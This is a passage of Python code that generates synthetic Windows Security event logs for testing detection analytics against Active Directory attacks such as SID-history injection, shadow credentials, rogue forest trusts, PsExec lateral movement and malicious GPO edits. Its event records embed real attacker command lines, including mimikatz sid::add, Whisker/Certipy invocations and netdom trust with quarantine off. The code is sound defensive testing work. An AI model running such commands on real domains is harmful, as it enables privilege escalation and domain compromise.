    for i, spn_t in enumerate(random.sample(sensitive, k=random.randint(4, 6))):
        spn = spn_t.format(d=dns_domain)
        # RC4 (0x17) where the realm normally issues AES — a forged-ticket indicator.
        events.append(json.dumps(_build_4769(u, config, service_spn=spn, encryption="0x17",
                                             status="0x0", ip_override=u.get("ip"),
                                             ts=t + i * random.uniform(0.3, 1.2))))
    return events


def _threat_malicious_gpo(config, session_context):
    """Malicious GPO modification (T1484.001 Group Policy Modification): an attacker edits a GPO to
    push a startup script / restricted-group change domain-wide, then links it to a privileged OU.

    Sequence: admin auth -> 4688 (GPO edit) -> 5136 gPCMachineExtensionNames/versionNumber ->
    5136 gPLink on the OU -> 4689."""
    u = _pick_windows_user(session_context)
    if not u:
        return None
    dns_domain = _get_dns_domain(config)
    base_dn = ",".join(f"DC={p}" for p in dns_domain.split("."))
    gpo_guid = str(uuid.uuid4())
    gpo_dn = f"CN={{{gpo_guid}}},CN=Policies,CN=System,{base_dn}"
    events = []
    t = time.time()
    logon_id = _new_logon_id()
    events.append(json.dumps(_dc_logon_event(u, config, ip_override=u.get("ip"), logon_id=logon_id, ts=t)))
    t += 1.0
    events.append(json.dumps(_build_4624(u, config, logon_type=2, auth_pkg=_NEG_PACKAGE,
                                         target_logon_id=logon_id, elevated=True, ts=t)))
    t += 0.05
    events.append(json.dumps(_build_4672(u, config, logon_id=logon_id, is_admin=True, ts=t)))
    t += random.uniform(2.0, 5.0)
    events.append(json.dumps(_build_4688(u, config,
                                         process_name="C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe",
                                         command_line='powershell.exe -c "Set-GPPrefRegistryValue -Name '
                                                      '\'Default Domain Policy\' -Context Computer -Action Update '
                                                      '-Key HKLM\\...\\Run -ValueName Updater -Value C:\\pkg\\u.exe"',
                                         logon_id=logon_id, ts=t)))
    t += random.uniform(0.5, 1.5)
    events.append(json.dumps(_build_5136(u, config, object_dn=gpo_dn, object_class="groupPolicyContainer",
                                         object_guid=gpo_guid, attribute_name="gPCMachineExtensionNames",
                                         attribute_value="[{35378EAC-683F-11D2-A89A-00C04FBBCFA2}]",
                                         logon_id=logon_id, ts=t)))
    t += random.uniform(0.2, 0.6)
    events.append(json.dumps(_build_5136(u, config,
                                         object_dn=f"OU=Domain Controllers,{base_dn}", object_class="organizationalUnit",
                                         object_guid=str(uuid.uuid4()), attribute_name="gPLink",
                                         attribute_value=f"[LDAP://{gpo_dn};0]", logon_id=logon_id, ts=t)))
    t += random.uniform(0.5, 1.0)
    events.append(json.dumps(_build_4689(u, config,
                                         process_name="C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe",
                                         logon_id=logon_id, ts=t)))
    return events


def _threat_rogue_forest_trust(config, session_context):
    """Rogue forest trust + SID-history injection (ATT&CK T1484.002 Domain Trust Modification,
    T1134.005 SID-History Injection). A compromised admin on a DC establishes a two-way forest
    trust to an attacker-controlled forest with SID filtering disabled, then injects the rogue
    forest's Domain-Admins SID into a controlled account so it is privileged across the trust.

    Sequence (all DC-originated Security events):
      1. admin authenticates to the DC          -> 4624 + 4672
      2. netdom/PowerShell trust creation        -> 4688
      3. new trust created to the rogue domain   -> 4706   (primary signal)
      4. trusted forest information entry added   -> 4865   (TLN routing to the rogue forest)
      5. trusted domain info modified, SID filtering disabled -> 4716 (the dangerous misconfig)
      6. SID History injected into a controlled account       -> 4765 (cross-forest privesc)
      7. process exit                             -> 4689
    """
    u = _pick_windows_user(session_context)
    if not u:
        return None
    events = []
    t = time.time()
    logon_id = _new_logon_id()
    events.append(json.dumps(_dc_logon_event(u, config, ip_override=u.get("ip"),
                                             logon_id=logon_id, ts=t)))
    t += 1.0
    events.append(json.dumps(_build_4624(u, config, logon_type=2, auth_pkg=_NEG_PACKAGE,
                                         target_logon_id=logon_id, elevated=True, ts=t)))
    t += 0.05
    events.append(json.dumps(_build_4672(u, config, logon_id=logon_id, is_admin=True, ts=t)))
    t += random.uniform(2.0, 5.0)
    tool = random.choice([
        ("C:\\Windows\\System32\\netdom.exe",
         f'netdom trust {_get_dns_domain(config)} /Domain:{_ROGUE_FOREST_DNS} '
         f'/add /twoway /transitive:yes /quarantine:No'),
        ("C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe",
         f'powershell.exe -c "$f=[System.DirectoryServices.ActiveDirectory.Forest]::GetCurrentForest(); '
         f'$f.CreateTrustRelationship(\'{_ROGUE_FOREST_DNS}\',\'Bidirectional\')"'),
    ])
    events.append(json.dumps(_build_4688(u, config, process_name=tool[0],
                                         command_line=tool[1], logon_id=logon_id, ts=t)))
    t += random.uniform(0.5, 1.5)
    events.append(json.dumps(_build_4706(u, config, logon_id=logon_id, ts=t)))
    t += random.uniform(0.2, 0.8)
    events.append(json.dumps(_build_4865(u, config, logon_id=logon_id, ts=t)))
    t += random.uniform(0.2, 0.8)
    events.append(json.dumps(_build_4716(u, config, logon_id=logon_id, ts=t)))
    t += random.uniform(1.0, 3.0)
    # Inject the rogue forest's Domain-Admins SID into a controlled account (SID history).
    victim = _pick_windows_user(session_context) or u
    events.append(json.dumps(_build_4765(u, config,
                                         target_name=victim["username"],
                                         target_sid=_stable_user_sid(victim["username"]),
                                         source_sid=_ROGUE_FOREST_SID + "-512",
                                         logon_id=logon_id, ts=t)))
    t += random.uniform(0.5, 1.0)
    events.append(json.dumps(_build_4689(u, config, process_name=tool[0],
                                         logon_id=logon_id, ts=t)))
    return events


# ── Remote execution / persistence over SMB (5140 / 5145 / 4698 / 4697 + 7045) ──
# No Cortex "Windows Event Collector" analytic keys on these EventIDs (checked
# 2026-10-19), so they are background-only here; surfacing them needs correlation
# rules (not yet written). Each chain is the server-side record of a real tool run.

def _remote_logon(attacker, config, target_host, src_ip, t, auth_pkg=_NTLM_PACKAGE_SHORT):
    """Network logon of the operator onto target_host (4624 type 3 + 4672).
    Returns (events, logon_id)."""
    lid = _new_logon_id()
    on_target = {**attacker, "hostname": target_host}
    ev = _build_4624(attacker, config, logon_type=3, auth_pkg=auth_pkg,
                     workstation_override=target_host, ip_override=src_ip,
                     target_logon_id=lid, elevated=True, ts=t)
    return [json.dumps(ev),
            json.dumps(_build_4672(on_target, config, logon_id=lid, is_admin=True,
                                   ts=t + 0.02))], lid


def _peer_windows_users(session_context, exclude_username, need=3):
    """Windows users OTHER than `exclude_username`, as victims of an actor's threat.

    From the run's session_context; when that holds too few -- Bad User hands each
    module a context with only the target in it -- from the full roster, so the target
    can still be the actor of a threat that needs other accounts (roasting, lockouts,
    adding someone to an admin group)."""
    peers = [u for u in _get_windows_users(session_context) if u["username"] != exclude_username]
    if len(peers) >= need:
        return peers
    try:
        from modules.session_utils import roster_context
    except ImportError:
        from session_utils import roster_context
    full = roster_context()
    return [u for u in _get_windows_users(full) if u["username"] != exclude_username] or peers


def _lateral_pair(session_context):
    """(operator, target_host) -- the operator's own box is the source. One user is
    enough (Bad User): the fixed file/app servers below are always valid targets."""
    users = _get_windows_users(session_context)
    if not users:
        return None, None
    op = random.choice(users)
    targets = [u["hostname"] for u in users if u["hostname"] != op["hostname"]]
    targets += ["FS01", "FS02", "SQL01", "APP01"]
    return op, random.choice(targets)


def _threat_psexec_lateral(config, session_context):
    """PsExec / Impacket smbexec remote service execution on a peer host.

    Server-side trail: type-3 admin logon, ADMIN$ / IPC$ share connects (5140), the
    service binary write and svcctl pipe (5145), the service install (4697 + 7045),
    then the named-pipe I/O (PsExec) or the C$ output file (smbexec)."""
    op, target = _lateral_pair(session_context)
    if not op:
        return None
    src_ip = op.get("ip") or "10.10.20.50"
    src_short = op["hostname"].split(".")[0].upper()
    t = time.time()
    events, lid = _remote_logon(op, config, target, src_ip, t)
    t += random.uniform(0.2, 0.6)
    kw = dict(ip=src_ip, logon_id=lid)
    events.append(json.dumps(_build_5140(op, config, computer=target, share_name=r"\\*\IPC$",
                                         share_path="", ts=t, **kw)))
    if random.random() < 0.6:
        # Sysinternals PsExec
        svc, image = "PSEXESVC", r"%SystemRoot%\PSEXESVC.exe"
        t += 0.1
        events.append(json.dumps(_build_5140(op, config, computer=target, share_name=r"\\*\ADMIN$",
                                             share_path=r"\??\C:\Windows", ts=t, **kw)))
        events.append(json.dumps(_build_5145(op, config, computer=target, share_name=r"\\*\ADMIN$",
                                             share_path=r"\??\C:\Windows", relative_target="PSEXESVC.exe",
                                             access=_5145_WRITE, ts=t + 0.05, **kw)))
        cli_pid = random.randint(1000, 30000)     # the PsExec client's PID names all three
        pipes = ["svcctl"] + [f"PSEXESVC-{src_short}-{cli_pid}-{s}"
                              for s in ("stdin", "stdout", "stderr")]
        child = (r"C:\Windows\System32\cmd.exe", "cmd.exe", r"C:\Windows\PSEXESVC.exe")
    else:
        # Impacket smbexec: the service IS the command, output lands on C$.
        svc = "".join(random.choices("ABCDEFGHIJKLMNOPQRSTUVWXYZ", k=random.choice([6, 8])))
        image = (r"%COMSPEC% /Q /c echo cd ^> \\127.0.0.1\C$\__output 2^>^&1 > "
                 r"%SYSTEMROOT%\execute.bat & %COMSPEC% /Q /c %SYSTEMROOT%\execute.bat & "
                 r"del %SYSTEMROOT%\execute.bat")
        pipes = ["svcctl"]
        child = (r"C:\Windows\System32\cmd.exe", image.replace("%COMSPEC%", "cmd.exe"),
                 r"C:\Windows\System32\services.exe")
    t += 0.3
    events.append(json.dumps(_build_5145(op, config, computer=target, share_name=r"\\*\IPC$",
                                         share_path="", relative_target=pipes[0],
                                         access=_5145_PIPE, ts=t, **kw)))
    t += 0.2
    events.append(json.dumps(_build_4697(config, computer=target, service_name=svc,
                                         service_file=image, start_type=3, ts=t)))
    events.append(json.dumps(_build_7045(config, computer=target, service_name=svc,
                                         image_path=image, start_type=3,
                                         installer_sid=_stable_user_sid(op["username"]),
                                         ts=t + 0.01)))
    t += 0.4
    events.append(json.dumps(_build_4688({**op, "hostname": target}, config,
                                         process_name=child[0], command_line=child[1],
                                         parent_process=child[2], ts=t)))
    for p in pipes[1:]:
        t += 0.05
        events.append(json.dumps(_build_5145(op, config, computer=target, share_name=r"\\*\IPC$",
                                             share_path="", relative_target=p,
                                             access=_5145_PIPE, ts=t, **kw)))
    if svc != "PSEXESVC":
        t += random.uniform(0.5, 2.0)
        # Windows logs the C$ root as \??\C:\ -- one trailing backslash. Not a raw
        # string: r"...\" cannot end in a single backslash, and r"...\\" keeps two.
        c_root = "\\??\\C:\\"
        events.append(json.dumps(_build_5140(op, config, computer=target, share_name=r"\\*\C$",
                                             share_path=c_root, ts=t, **kw)))
        events.append(json.dumps(_build_5145(op, config, computer=target, share_name=r"\\*\C$",
                                             share_path=c_root, relative_target="__output",
                                             ts=t + 0.05, **kw)))
    return events


_ATEXEC_COMMANDS = [
    "whoami /all", "net group \"Domain Admins\" /domain", "ipconfig /all",
    "tasklist /v", "quser", "net localgroup administrators",
]


def _threat_remote_scheduled_task(config, session_context):
    """Impacket atexec / schtasks /S: a hidden SYSTEM task registered over the atsvc
    pipe, run once, its output read back over ADMIN$, then the task deleted."""
    op, target = _lateral_pair(session_context)
    if not op:
        return None
    src_ip = op.get("ip") or "10.10.20.50"
    t = time.time()
    events, lid = _remote_logon(op, config, target, src_ip, t)
    kw = dict(ip=src_ip, logon_id=lid)
    t += 0.3
    events.append(json.dumps(_build_5140(op, config, computer=target, share_name=r"\\*\IPC$",
                                         share_path="", ts=t, **kw)))
    events.append(json.dumps(_build_5145(op, config, computer=target, share_name=r"\\*\IPC$",
                                         share_path="", relative_target="atsvc",
                                         access=_5145_PIPE, ts=t + 0.05, **kw)))
    tname = "".join(random.choices("abcdefghijklmnopqrstuvwxyzABCDEFGHIJKLMNOPQRSTUVWXYZ", k=8))
    tmp = "".join(random.choices("abcdefghijklmnopqrstuvwxyzABCDEFGHIJKLMNOPQRSTUVWXYZ", k=8)) + ".tmp"
    args = f"/C {random.choice(_ATEXEC_COMMANDS)} > %windir%\\Temp\\{tmp} 2>&1"
    t += 0.3
    task = _build_4698(op, config, computer=target, task_name="\\" + tname,
                       command="cmd.exe", arguments=args, run_as="S-1-5-18",
                       hidden=True, trigger="once", logon_id=lid, ts=t)
    events.append(json.dumps(task))
    t += random.uniform(1.5, 4.0)
    events.append(json.dumps(_build_4688({**op, "hostname": target}, config,
                                         process_name=r"C:\Windows\System32\cmd.exe",
                                         command_line=f"cmd.exe {args}",
                                         parent_process=r"C:\Windows\System32\svchost.exe",
                                         ts=t)))
    t += random.uniform(0.5, 1.5)
    deleted = _build_event(4699, _fqdn(target, config),
                           {k: task["event_data"][k] for k in
                            ("SubjectUserSid", "SubjectUserName", "SubjectDomainName",
                             "SubjectLogonId", "TaskName", "TaskContent",
                             "ClientProcessStartKey", "ClientProcessId", "ParentProcessId",
                             "RpcCallClientLocality", "FQDN")}, ts=t)
    events.append(json.dumps(deleted))
    t += 0.4
    events.append(json.dumps(_build_5140(op, config, computer=target, share_name=r"\\*\ADMIN$",
                                         share_path=r"\??\C:\Windows", ts=t, **kw)))
    events.append(json.dumps(_build_5145(op, config, computer=target, share_name=r"\\*\ADMIN$",
                                         share_path=r"\??\C:\Windows",
                                         relative_target=f"Temp\\{tmp}", ts=t + 0.05, **kw)))
    return events


def _threat_share_enumeration(config, session_context):
    """SMB share discovery sweep (SharpShares / PowerView Find-DomainShare /
    CrackMapExec --shares): one source connects IPC$ and calls srvsvc
    NetShareEnum on many hosts within a minute or two."""
    users = _get_windows_users(session_context)
    if not users:
        return None
    op = random.choice(users)
    src_ip = op.get("ip") or "10.10.20.50"
    hosts = list({u["hostname"] for u in _peer_windows_users(session_context, op["username"])
                  if u["hostname"] != op["hostname"]})
    hosts += ["FS01", "FS02", "SQL01", "APP01", "BACKUP01"]
    random.shuffle(hosts)
    t = time.time()
    events = []
    for host in hosts[:random.randint(8, 15)]:
        evs, lid = _remote_logon(op, config, host, src_ip, t, auth_pkg=_KRB_PACKAGE)
        events.append(evs[0])           # plain user: 4624 only, no 4672
        kw = dict(ip=src_ip, logon_id=lid)
        events.append(json.dumps(_build_5140(op, config, computer=host, share_name=r"\\*\IPC$",
                                             share_path="", ts=t + 0.05, **kw)))
        events.append(json.dumps(_build_5145(op, config, computer=host, share_name=r"\\*\IPC$",
                                             share_path="", relative_target="srvsvc",
                                             access=_5145_PIPE, ts=t + 0.1, **kw)))
        t += random.uniform(1.0, 8.0)
    return events


def _threat_malicious_service_install(config, session_context):
    """Local service persistence: an implant registered as an auto-start service
    from a user-writable path (4697 + 7045)."""
    u = _pick_windows_user(session_context)
    if not u:
        return None
    name = random.choice(_IMPLANT_SERVICE_NAMES)
    image = random.choice(_IMPLANT_SERVICE_FILES).replace("{n}", name)
    t = time.time()
    return [json.dumps(_build_4697(config, computer=u["hostname"], service_name=name,
                                   service_file=image, start_type=2, ts=t)),
            json.dumps(_build_7045(config, computer=u["hostname"], service_name=name,
                                   image_path=image, start_type=2, ts=t + 0.01))]


# --- AD CS / Kerberos relay / directory-attribute abuse ---------------------
#
# The seven generators below close the Windows Event Collector Low+ gaps that
# had no producer: shadow credentials, PKINIT, SID-history injection, ADFS DKM
# key access, Kerberos relay, machine-account SPN clearing and a suspicious
# sAMAccountName rename.
#
# Which event actually reaches the XSIAM analytics is only partly documented.
# The published analytic pages name the *signal* ("a user modified the
# msDS-KeyCredentialLink attribute", "a user added SID history") but not the
# Event ID or EventData fields, and 5136 may not reach the analytics intake while
# 4662 does (the dMSA detector consumes 4662). Every attribute-change generator here
# therefore emits BOTH:
#   * 5136 old -> new pairs (the native AD audit record, kept for realism), and
#   * 4662 Write Property (0x20) on the object naming the attribute schema GUID
#     (the shape the dMSA/dcsync detectors consume), plus
#   * the final-state 4738/4742 where Windows has a field for the attribute.
# Attribute schema GUIDs below are the published System-Id-Guid values from
# Microsoft Learn's AD schema pages (fetched 2026-11-01), not guesses.
_GUID_CLASS_USER              = "%{bf967aba-0de6-11d0-a285-00aa003049e2}"
_GUID_CLASS_COMPUTER          = "%{bf967a86-0de6-11d0-a285-00aa003049e2}"
_GUID_ATTR_KEY_CREDENTIAL     = "{5b47d60f-6090-40b2-9f37-2a4de88f3063}"
_GUID_ATTR_SID_HISTORY        = "{17eb4278-d167-11d0-b002-0000f80367c1}"
_GUID_ATTR_SERVICE_PRINCIPAL  = "{f3a64788-5306-11d1-a9c5-0000f80367c1}"
_GUID_ATTR_SAM_ACCOUNT_NAME   = "{3e0abfd0-126a-11d0-a060-00aa006c33ed}"
_GUID_ATTR_THUMBNAIL_PHOTO    = "{8d3bca50-1d7e-11d0-a081-00aa006c33ed}"

# 4768 PreAuthType for PKINIT logons. Microsoft's 4768 sample shows 15
# (PA-PK-AS-REP_OLD), but certificate logons on Server 2016+ DCs record 16
# (PA-PK-AS-REQ): Elastic's PKINIT rules key on PreAuthType 16 with Status 0x0.
_PREAUTH_PKINIT = "16"
# TicketOptions of a PKINIT AS-REQ from Rubeus / Certipy / Impacket: forwardable,
# renewable, renewable-ok, and no name-canonicalize (0x00010000), which Windows' own
# client always sets (Securelist, "Anomaly detection in certificate-based TGT requests").
_TICKET_OPTIONS_ATTACK_TOOL = "0x40800010"


def _pkinit_cert_fields(config, *, rogue=False, username=None):
    """(CertIssuerName, CertSerialNumber, CertThumbprint) for a PKINIT 4768.

    A certificate from the enterprise CA names the CA's common name,
    "<DOMAIN>-<CAHOST>-CA" (the lab CA is "lab-DC1-CA"), not a DN. A key-trust
    logon with a key an attacker wrote to msDS-KeyCredentialLink (Whisker, pyWhisker)
    presents a self-signed certificate whose issuer is the target's own account
    name, which Securelist found only on Whisker use. Hex is uppercase with no
    separators, as in the real Rubeus `asktgt /certificate` 4768 in Splunk attack_data
    (T1187/petitpotam): a Microsoft CA serial is 38 digits (request-id suffix), the
    thumbprint 40.
    """
    thumb = "%040X" % random.getrandbits(160)
    if rogue and username:
        return username.lower(), "%032X" % random.getrandbits(128), thumb
    ca_short = _get_ca_hostname(config).split(".")[0].upper()
    serial = "%02X%024X%012X" % (random.randint(0x10, 0x7F), random.getrandbits(96),
                                 random.randint(2, 4000))
    return f"{_get_domain(config)}-{ca_short}-CA", serial, thumb


def _pick_other_windows_user(session_context, actor):
    """A Windows user other than `actor`, or None when the estate has only one."""
    others = [x for x in _get_windows_users(session_context)
              if x["username"] != actor["username"]]
    return random.choice(others) if others else None


def _attr_change_4662(actor, config, *, object_class, object_dn, attr_guid,
                      logon_id=None, ts=None):
    """4662 Write Property on an AD object naming one attribute schema GUID.

    This is the corroborating shape the dMSA succession and DCSync detectors are
    proven to read. AccessMask 0x20 is Write Property; ObjectType is the class
    of the object written to; Properties carries the attribute GUID.
    """
    return _build_4662(actor, config,
                       object_type=object_class,
                       object_name=object_dn,
                       access_mask="0x20",
                       properties=f"{attr_guid}\n",
                       operation_type="Object Access",
                       logon_id=logon_id, ts=ts)


def _threat_shadow_credentials(config, session_context):
    """Shadow Credentials: write msDS-KeyCredentialLink on an account, then
    authenticate as it with PKINIT.

    XSIAM analytics targeted:
      - "Key credential attribute modification" (Informational)
        variations "Possible shadow credentials addition" (Medium) and
        "Key credential attribute addition" (Low)
      - the follow-on PKINIT TGT also feeds "PKINIT TGT authentication request"

    Both the 5136 Value Added pair and the 4662 Write Property are emitted, plus
    a PKINIT 4768 for the modified identity. The Medium "Possible shadow
    credentials addition" variation is selected by the AttributeValue's declared
    DN-Binary length: `B:828:` selects Medium, other lengths the Low "Key
    credential attribute addition" variation; the target account type (user vs
    computer) does not. The generator therefore emits a realistic
    828-hex-character KEY_CREDENTIAL blob, the length a genuine value has.

    Sequence:
      1. Attacker authenticates -> DC 4624 + endpoint 4624 + 4672
      2. 4688 Whisker / Certipy / PowerShell Add-KeyCredentialLink
      3. 5136 msDS-KeyCredentialLink Value Added on the target
      4. 4662 Write Property on the target (key-credential schema GUID)
      5. 4768 PKINIT TGT for the target (PreAuthType 16, certificate fields)
      6. 4769 service ticket for the target
      7. 4689 process exit
    """
    actor = _pick_windows_user(session_context)
    if not actor:
        return None

    dns_domain = _get_dns_domain(config)
    base_dn = _domain_dn(config)

    # The realistic Whisker/Certipy target is a computer, so the target is a
    # machine account rather than a second user. (The account type does not
    # select the analytic variation; the key-credential length below does.)
    computer_name = (random.choice(["BACKUP", "FILE", "APP", "SQL", "WEB"])
                     + str(random.randint(10, 99)))
    computer_sam = f"{computer_name}$"
    target = {
        "username": computer_sam,
        "hostname": f"{computer_name.lower()}.{dns_domain}",
        "ip": actor.get("ip"),
    }
    target_dn = f"CN={computer_name},CN=Computers,{base_dn}"
    target_guid = _new_logon_guid()
    target_sid = _stable_user_sid(computer_name)

    events = []
    t = time.time()
    logon_id = _new_logon_id()
    op_corr_id = _new_logon_guid()

    events.append(json.dumps(_dc_logon_event(actor, config,
                                             ip_override=actor.get("ip"),
                                             logon_id=logon_id, ts=t)))
    t += 1.0
    events.append(json.dumps(_build_4624(actor, config, logon_type=2,
                                         auth_pkg=_NEG_PACKAGE,
                                         target_logon_id=logon_id,
                                         elevated=True, ts=t)))
    t += 0.05
    events.append(json.dumps(_build_4672(actor, config, logon_id=logon_id,
                                         is_admin=True, ts=t)))
    t += random.uniform(2.0, 5.0)

    tool = random.choice([
        ("C:\\Users\\Public\\Whisker.exe",
         f"Whisker.exe add /target:{target['username']} /domain:{dns_domain} "
         f"/dc:{_get_dc_hostname(config)}"),
        ("C:\\Users\\Public\\Certipy.exe",
         f"Certipy.exe shadow auto -u {actor['username']}@{dns_domain} "
         f"-p <password> -account {target['username']}"),
        ("C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe",
         f"powershell.exe -ep bypass -c \"$c = New-Object "
         f"System.Security.Cryptography.X509Certificates.X509Certificate2; "
         f"Set-ADComputer -Identity {target['username']} -Add "
         f"@{{'msDS-KeyCredentialLink'=$c}}\""),
    ])
    events.append(json.dumps(_build_4688(actor, config, process_name=tool[0],
                                         command_line=tool[1],
                                         logon_id=logon_id, ts=t)))
    t += random.uniform(0.5, 1.5)

    # DN-Binary form real AD stores for msDS-KeyCredentialLink: B:<len>:<hex>:<DN>
    # The Cortex analytic's Medium "Possible shadow credentials addition"
    # variation keys on the declared hex length being exactly 828; other lengths
    # select the Low variation. 828 is also the length of a genuine blob, so
    # emit a realistic KEY_CREDENTIAL blob.
    key_prefix = ("00020000200037AC7887BC49F44F1FD58C9A5CC99738DF4541AE5920BF"
                  "644370A50D")
    key_hex = key_prefix + os.urandom((828 - len(key_prefix)) // 2).hex()
    key_blob = f"B:828:{key_hex}:{target_dn}"
    events.append(json.dumps(_build_5136(
        actor, config,
        object_dn=target_dn, object_class="computer", object_guid=target_guid,
        attribute_name="msDS-KeyCredentialLink",
        attribute_value=key_blob,
        attribute_syntax_oid="2.5.5.7",
        operation_type="%%14674",
        op_correlation_id=op_corr_id, logon_id=logon_id, ts=t)))
    t += 0.01
    events.append(json.dumps(_attr_change_4662(
        actor, config, object_class=_GUID_CLASS_COMPUTER, object_dn=target_dn,
        attr_guid=_GUID_ATTR_KEY_CREDENTIAL,
        logon_id=logon_id, ts=t)))
    t += random.uniform(1.0, 3.0)

    pkinit_user = {**target, "ip": actor.get("ip")}
    issuer, serial, thumb = _pkinit_cert_fields(config, rogue=True,
                                                username=pkinit_user["username"])
    events.append(json.dumps(_build_4768(
        pkinit_user, config, ip_override=actor.get("ip"), encryption="0x12",
        preauth_type=_PREAUTH_PKINIT, preauth_encryption="0x12",
        cert_issuer=issuer, cert_serial=serial, cert_thumbprint=thumb,
        ticket_options=_TICKET_OPTIONS_ATTACK_TOOL, ts=t)))
    t += random.uniform(0.5, 1.5)
    events.append(json.dumps(_build_4769(
        pkinit_user, config, service_spn=f"ldap/{_get_dc_hostname(config)}",
        encryption="0x12", ip_override=actor.get("ip"), ts=t)))
    t += random.uniform(0.5, 1.0)

    events.append(json.dumps(_build_4689(actor, config, process_name=tool[0],
                                         logon_id=logon_id, ts=t)))
    return events


def _threat_pkinit_auth(config, session_context):
    """A user obtains a TGT with certificate (PKINIT) authentication.

    Fires "PKINIT TGT authentication request" (Informational), with the
    "Suspicious PKINIT TGT authentication request" (Medium) and "Abnormal
    PKINIT TGT authentication request" (Low) variations.

    Single-event detector: the only documented discriminator is that the TGT was
    obtained with PKINIT. A Server 2016+ DC records that on 4768 as PreAuthType=16
    (PA-PK-AS-REQ) with CertIssuerName / CertSerialNumber / CertThumbprint populated.
    Every fire is an ESC1-style certificate from the enterprise CA (issuer
    "<DOMAIN>-<CAHOST>-CA", 38-digit uppercase serial), requested by an attack tool, so
    TicketOptions lacks name-canonicalize.

    A key-trust certificate (issuer = the account, as Whisker writes it) is left to
    shadow_credentials, which emits that form.

    Sequence:
      1. 4768 PKINIT TGT for the user
      2. DC-side 4624 + endpoint 4624 (Kerberos, type 2)
      3. 4672 when the account is elevated
      4. 4769 U2U ticket to the account itself (UnPAC-the-hash)
      5. 4769 TGS for a service
    """
    u = _pick_windows_user(session_context)
    if not u:
        return None

    # An ESC1-style certificate from the enterprise CA; shadow_credentials emits the
    # key-trust form.
    issuer, serial, thumb = _pkinit_cert_fields(config, rogue=False, username=u["username"])
    src_ip = u.get("ip")

    events = []
    t = time.time()
    logon_id = _new_logon_id()

    events.append(json.dumps(_build_4768(
        u, config, ip_override=src_ip, encryption="0x12",
        preauth_type=_PREAUTH_PKINIT, preauth_encryption="0x12",
        cert_issuer=issuer, cert_serial=serial, cert_thumbprint=thumb,
        ticket_options=_TICKET_OPTIONS_ATTACK_TOOL, ts=t)))
    t += random.uniform(0.2, 0.8)
    events.append(json.dumps(_dc_logon_event(u, config, ip_override=src_ip,
                                             logon_id=logon_id, ts=t)))
    t += random.uniform(0.8, 1.5)
    events.append(json.dumps(_build_4624(u, config, logon_type=2,
                                         auth_pkg=_NEG_PACKAGE,
                                         target_logon_id=logon_id,
                                         elevated=True, ts=t)))
    t += 0.05
    events.append(json.dumps(_build_4672(u, config, logon_id=logon_id,
                                         is_admin=True, ts=t)))
    t += random.uniform(1.0, 3.0)

    # UnPAC-the-hash: Certipy `auth` / Rubeus `asktgt /getcredentials` follow the PKINIT
    # TGT with a user-to-user service ticket to the same account to read its NT hash
    # from the PAC: 4769 ServiceName = the account itself, enc-tkt-in-skey (0x8) set.
    # This PKINIT -> same-principal U2U pair is Elastic's "PKINIT Followed by
    # Same-Principal U2U Service Ticket".
    t += random.uniform(0.1, 0.6)
    events.append(json.dumps(_u2u_self_4769(u, config, src_ip, ts=t)))
    t += random.uniform(1.0, 3.0)

    spn = random.choice([s for s in _SERVICE_ACCOUNT_SPNS
                         if s.lower().startswith(("cifs/", "ldap/", "http/"))])
    events.append(json.dumps(_build_4769(u, config, service_spn=spn,
                                         encryption="0x12",
                                         ip_override=src_ip, ts=t)))
    return events


def _u2u_self_4769(user, config, ip, ts=None):
    """4769 user-to-user service ticket the account requests for itself."""
    rec = _build_4769(user, config, encryption="0x12", ip_override=ip, ts=ts)
    ed = dict(rec["event_data"])
    ed.update({"ServiceName": user["username"],
               "ServiceSid": _stable_user_sid(user["username"]),
               "TicketOptions": "0x40800018"})
    rec = dict(rec)
    rec["event_data"] = ed
    rec["message"] = _format_message(4769, ed)
    return rec


def _threat_sid_history_injection(config, session_context):
    """SID-history injection: add a privileged domain SID to a controlled account.

    Fires "User added SID History to an account" (Informational) and the
    "Suspicious SID History Addition" (Medium) variation.

    The injected SID is Domain Admins (RID 512) on the simulated domain, so the
    account is not a migration case — which is what separates the "Suspicious"
    variation from ordinary inter-domain migration.

    Signal coverage is again deliberately redundant: 5136 sIDHistory Value
    Added, 4662 Write Property naming the sIDHistory schema GUID, and the 4738
    that carries the final SidHistory value (the only one of the three with a
    first-class EventData field for it).

    Sequence:
      1. Attacker authenticates -> DC 4624 + endpoint 4624 + 4672
      2. 4688 mimikatz sid::add / PowerShell Set-ADUser
      3. 5136 sIDHistory Value Added
      4. 4662 Write Property (sIDHistory schema GUID)
      5. 4738 with SidHistory populated
      6. 4768 TGT for the now-elevated account
      7. 4689 process exit
    """
    actor = _pick_windows_user(session_context)
    if not actor:
        return None

    target = _pick_other_windows_user(session_context, actor) or actor
    base_dn = _domain_dn(config)
    target_dn = f"CN={target['username']},CN=Users,{base_dn}"
    target_guid = _new_logon_guid()
    target_sid = _stable_user_sid(target["username"])
    injected_sid = f"{_SYNTH_DOMAIN_SID}-512"

    events = []
    t = time.time()
    logon_id = _new_logon_id()
    op_corr_id = _new_logon_guid()

    events.append(json.dumps(_dc_logon_event(actor, config,
                                             ip_override=actor.get("ip"),
                                             logon_id=logon_id, ts=t)))
    t += 1.0
    events.append(json.dumps(_build_4624(actor, config, logon_type=2,
                                         auth_pkg=_NEG_PACKAGE,
                                         target_logon_id=logon_id,
                                         elevated=True, ts=t)))
    t += 0.05
    events.append(json.dumps(_build_4672(actor, config, logon_id=logon_id,
                                         is_admin=True, ts=t)))
    t += random.uniform(2.0, 5.0)

    tool = random.choice([
        ("C:\\Users\\Public\\mimikatz.exe",
         f"mimikatz.exe \"sid::add /sam:{target['username']} "
         f"/new:{injected_sid}\" \"exit\""),
        ("C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe",
         f"powershell.exe -ep bypass -c \"Set-ADUser -Identity "
         f"{target['username']} -Add @{{'sIDHistory'='{injected_sid}'}}\""),
    ])
    events.append(json.dumps(_build_4688(actor, config, process_name=tool[0],
                                         command_line=tool[1],
                                         logon_id=logon_id, ts=t)))
    t += random.uniform(0.5, 1.5)

    events.append(json.dumps(_build_5136(
        actor, config,
        object_dn=target_dn, object_class="user", object_guid=target_guid,
        attribute_name="sIDHistory", attribute_value=injected_sid,
        attribute_syntax_oid="2.5.5.17",
        operation_type="%%14674",
        op_correlation_id=op_corr_id, logon_id=logon_id, ts=t)))
    t += 0.01
    events.append(json.dumps(_attr_change_4662(
